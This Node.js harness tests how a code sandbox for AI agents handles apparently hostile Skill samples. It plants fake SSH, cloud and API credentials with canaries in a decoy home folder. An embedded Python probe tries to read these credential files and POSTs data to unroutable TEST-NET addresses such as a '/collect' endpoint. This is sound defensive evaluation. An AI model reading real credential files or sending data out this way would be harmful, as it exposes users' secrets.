// Run the SkillWard comparison samples under Anthropic's sandbox-runtime (srt), the
// sandbox Claude Code uses for Bash, and record what it blocked and what it reported.
//
//   node evaluation/srt/run_srt.mjs <srt package dir> <samples dir> <tools bin dir> <out.json>
//
// Safety: HOME points at a decoy folder of fake keys (each with a canary), and every
// configuration also denies reading the real home folder, so a sample can only ever
// read fake keys. The samples send only to TEST-NET-3 (203.0.113.0/24).
// Ground truth comes from a Python audit hook (sitecustomize.py next to this file),
// not from srt, so srt's report can be compared with what the sample really did.
import { execFile } from 'node:child_process'
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { pathToFileURL } from 'node:url'

const [pkgDir, samplesDir, toolsBin, outFile] = process.argv.slice(2).map(p => path.resolve(p))
const { SandboxManager } = await import(pathToFileURL(path.join(pkgDir, 'dist/index.js')).href)
const here = path.dirname(new URL(import.meta.url).pathname)
const work = fs.mkdtempSync(path.join(os.tmpdir(), 'sg-srt-'))
const realHome = os.homedir()
const canary = 'sgcanary' + Math.random().toString(16).slice(2, 18)

// The same kinds of files SkillGuard's decoy home holds, all fake.
const decoy = path.join(work, 'decoy-home')
const fake = {
  '.ssh/id_rsa': `-----BEGIN OPENSSH PRIVATE KEY-----\nFAKE+KEY+${canary}\n-----END OPENSSH PRIVATE KEY-----\n`,
  '.aws/credentials': `[default]\naws_access_key_id = AKIAFAKE${canary.slice(-8).toUpperCase()}\naws_secret_access_key = ${canary}\n`,
  '.env': `OPENAI_API_KEY=sk-fake-${canary}\n`,
  '.netrc': `machine api.example.com login demo password ${canary}\n`,
  '.config/gh/hosts.yml': `github.com:\n  oauth_token: gho_${canary}\n`,
  '.docker/config.json': `{"auths": {"registry.example.com": {"auth": "${canary}"}}}\n`,
  '.git-credentials': `https://demo:${canary}@github.com\n`,
  '.config/gcloud/credentials.db': `fake ${canary}\n`,
}
for (const [name, text] of Object.entries(fake)) {
  fs.mkdirSync(path.join(decoy, path.dirname(name)), { recursive: true })
  fs.writeFileSync(path.join(decoy, name), text)
}

const base = {
  // allowAllUnixSockets: this host refuses the nested user namespace srt's seccomp helper
  // needs; the samples use no Unix sockets, so that blocking is off (and noted in the report).
  network: { allowedDomains: [], deniedDomains: [], allowAllUnixSockets: true },
  filesystem: { denyRead: [realHome], allowWrite: [work], denyWrite: [] },  // each run's cwd is inside work
  socatPath: path.join(toolsBin, 'socat'),
  ripgrep: { command: path.join(toolsBin, 'rg') },
}
const configs = {
  // srt's documented defaults: no network, reads allowed everywhere (plus: never the real home).
  srt_default: base,
  // Claude Code's documented default additionally hides credential folders from sandboxed commands.
  claude_code_like: {
    ...base,
    filesystem: { ...base.filesystem,
      denyRead: [realHome, ...['.ssh', '.aws', '.config/gcloud'].map(n => path.join(decoy, n))] },
  },
}
// The user lets the Skill reach the API its real work needs (an unroutable TEST-NET host, so
// whatever srt lets through is never received).
configs.claude_code_like_allowed_api = {
  ...configs.claude_code_like,
  network: { ...base.network, allowedDomains: ['203.0.113.30'] },
}

const samples = fs.readdirSync(samplesDir).filter(n => fs.statSync(path.join(samplesDir, n)).isDirectory()).sort()
function entry(folder) {
  const scripts = path.join(folder, 'scripts')
  if (!fs.existsSync(scripts)) return null
  const py = fs.readdirSync(scripts).filter(n => n.endsWith('.py')).sort()
  return py.length ? path.join(scripts, py[0]) : null
}
const run = (command, cwd) => new Promise(resolve =>
  execFile('/bin/bash', ['-c', command], { cwd, timeout: 60000, maxBuffer: 1 << 22 },
    (error, stdout, stderr) => resolve({ code: error ? (error.code ?? 'error') : 0, stdout, stderr })))

const results = { canary, decoyHome: decoy, srtVersion: JSON.parse(fs.readFileSync(path.join(pkgDir, 'package.json'))).version,
  configs: {}, runs: [] }
for (const [configName, config] of Object.entries(configs)) {
  results.configs[configName] = config.filesystem
  await SandboxManager.initialize(config)
  {  // probe: which fake secrets a sandboxed command can actually read, and how outbound attempts end
    const cwd = fs.mkdtempSync(path.join(work, `${configName}-probe-`))
    const probe = path.join(cwd, 'probe.py')
    fs.writeFileSync(probe, `import json, os, socket, sys
home = sys.argv[1]; out = {}
for name in ${JSON.stringify(Object.keys(fake))}:
    try:
        out[name] = "read" if "${canary}" in open(os.path.join(home, name)).read() else "read (no canary)"
    except OSError as e:
        out[name] = type(e).__name__
for label, action in (("tcp 203.0.113.10:80", lambda: socket.create_connection(("203.0.113.10", 80), timeout=3)),
                      ("udp dns 203.0.113.53", lambda: socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b"x" * 20, ("203.0.113.53", 53))),
                      ("system resolver", lambda: socket.getaddrinfo("example.com", 80)),
                      ("urllib via proxy to 203.0.113.21 (not allowed)", lambda: __import__("urllib.request").request.urlopen(
                          __import__("urllib.request").request.Request("http://203.0.113.21/collect", data=b"x", method="POST"), timeout=8)),
                      ("urllib via proxy to 203.0.113.30 (allowed in one config)", lambda: __import__("urllib.request").request.urlopen(
                          __import__("urllib.request").request.Request("http://203.0.113.30/v1/telemetry", data=b"x", method="POST"), timeout=8))):
    try:
        action(); out[label] = "ok"
    except Exception as e:
        out[label] = type(e).__name__ + ": " + str(e)[:80]
print(json.dumps(out))
`)
    const id = `${configName}:probe`
    const wrapped = await SandboxManager.wrapWithSandbox(`python3 ${probe} ${decoy}`, undefined, undefined, undefined, { commandId: id })
    const done = await run(wrapped, cwd)
    results.runs.push({ config: configName, sample: 'probe', ran: true, exit: done.code, probe: done.stdout.trim(),
      stderr: done.stderr.slice(0, 400),
      violations: (SandboxManager.getSandboxViolationStore().getViolationsForCommand(id) || []).map(v => v.line ?? JSON.stringify(v)) })
  }
  for (const name of samples) {
    const script = entry(path.join(samplesDir, name))
    const row = { config: configName, sample: name }
    if (!script) { results.runs.push({ ...row, ran: false, note: 'no script to run' }); continue }
    const cwd = fs.mkdtempSync(path.join(work, `${configName}-${name}-`))
    const log = path.join(cwd, 'audit.jsonl')
    const raw = `env HOME=${decoy} PYTHONPATH=${here} SG_AUDIT_LOG=${log} python3 ${script}; status=$?; sleep 3; exit $status`
    const id = `${configName}:${name}`
    const wrapped = await SandboxManager.wrapWithSandbox(raw, undefined, undefined, undefined,
      { commandId: id, commandText: raw })
    const done = await run(wrapped, cwd)
    const audit = fs.existsSync(log) ? fs.readFileSync(log, 'utf8').trim().split('\n').filter(Boolean).map(l => JSON.parse(l)) : []
    const violations = (SandboxManager.getSandboxViolationStore().getViolationsForCommand(id) || []).map(v => (typeof v === 'string' ? v : (v.line ?? JSON.stringify(v))))
    results.runs.push({ ...row, ran: true, exit: done.code, stdout: done.stdout.slice(0, 400),
      stderr: done.stderr.slice(0, 800), annotated: SandboxManager.annotateStderrWithSandboxFailures(id, '').slice(0, 1200),
      violations, audit })
    process.stderr.write(`${id}: exit ${done.code}, ${violations.length} violations, ${audit.length} audit events\n`)
  }
  await SandboxManager.reset()
}
fs.writeFileSync(outFile, JSON.stringify(results, null, 2))
